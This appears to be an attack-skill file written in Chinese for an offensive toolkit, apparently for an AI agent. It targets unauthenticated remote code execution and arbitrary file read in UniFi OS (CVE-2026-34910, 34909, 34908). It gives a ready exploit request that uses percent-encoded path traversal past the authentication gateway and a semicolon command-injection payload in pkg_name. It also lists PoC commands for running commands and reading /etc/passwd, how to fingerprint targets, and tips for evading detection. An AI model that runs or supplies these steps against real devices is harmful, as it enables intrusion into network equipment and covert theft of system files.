---
name: unifi-os-unauth-rce-2026
aliases: ["网络控制器没登录就能拿shell", "那台网关管理页没认证能执行命令", "无线控制器面板未授权打点", "管理口默认口令进不去还能打吗"]
description: "Use when 目标跑 UniFi OS（10.0 未认证 RCE 在野）。"
version: 1.0.0
tags: [unifi, ubiquiti, unifi-os, unifi-os-server, cve-2026-34910, cve-2026-34909, cve-2026-34908, 34910, 34909, unauth, rce, command-injection, path-traversal, file-read, nginx, auth-gateway, raw-uri, normalized-uri, percent-encoding, cisa-kev, mirai, azsxd, 8443, pkg-name]
---

# UniFi OS 未认证 RCE + 任意文件读

```
CVE-2026-34910  未认证命令注入 RCE   CVSS 10.0
CVE-2026-34909  路径穿越任意文件读    CVSS 10.0
CVE-2026-34908  认证绕过（同一原语）
CISA KEV 收录 · 在野被 Mirai 衍生僵尸网络利用（azsxd 植入体）
```

## 根因（一句话）

**认证网关按 RAW URI 判公开，路由按 NORMALIZED URI 派发。**
`/api/auth/validate-sso/` 前缀被当作公开路径 → 用百分号编码塞穿越，
两侧看到的东西不一样：

```
nginx 看到  /api/auth/validate-sso/..%2f..%2f..%2fproxy/...   ← 公开，放行
Puma 看到   /proxy/...                                        ← 已到内部 handler
```

## 一条请求打完

```http
GET /api/auth/validate-sso/..%2f..%2f..%2fproxy/users/api/v2/ucs/update/latest_package?pkg_name=<CMD>&by_cmd=true HTTP/1.1
Host: TARGET:8443
```

**注入原理**：handler 把 `pkg_name` 拼进 `/bin/sh -c "sudo systemctl stop <pkg_name>"`，
没过滤分号：

```
pkg_name=evil;id>/tmp/pwned;   →   sudo systemctl stop evil;id>/tmp/pwned;
```

## 工具

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/Boreas37__CVE-2026-34910-PoC

# 1. 非破坏性探测（先跑这个）
python3 CVE-2026-34910.py https://TARGET:8443 --check

# 2. 执行命令
python3 CVE-2026-34910.py https://TARGET:8443 "id > /tmp/pwned.txt"

# 3. 落盘证明
python3 CVE-2026-34910.py https://TARGET:8443 --proof

# 4. 任意文件读（34909）
python3 CVE-2026-34910.py https://TARGET:8443 --read /etc/passwd
```

目录里还有 `CVE-2026-34908-unifi-auth-bypass.yaml`（nuclei 模板）。

## 判据

```
L1  --check 返回非 404/401              → 认证网关分歧成立
L2  --proof 成功 + --read /etc/passwd   → 两条都通
L3  "id > /tmp/..." 后用 file-read 读回 → RCE 确认（不需要反弹）
```

## 指纹

```
端口 8443（UniFi OS 管理）
响应头 / 登录页出现 UniFi OS / Ubiquiti
/ api/auth/validate-sso/ 前缀存在
```

## 坑

- 云钥匙（UniFi Cloud Key）和老版控制器不一定在 8443，先扫。
- `pkg_name` 里有空格要 URL 编码；分号是注入点不是分隔符。
- **这条在 CISA KEV 里**，目标大概率已打补丁；先 `--check` 再动手。
- 打完在 `/tmp` 留文件会被发现，用 `--read` 读系统文件更隐蔽。

## 关联

`file-path-miss-pack-2026`（同一穿越原语）、`webapp-rce-pack-2026`。
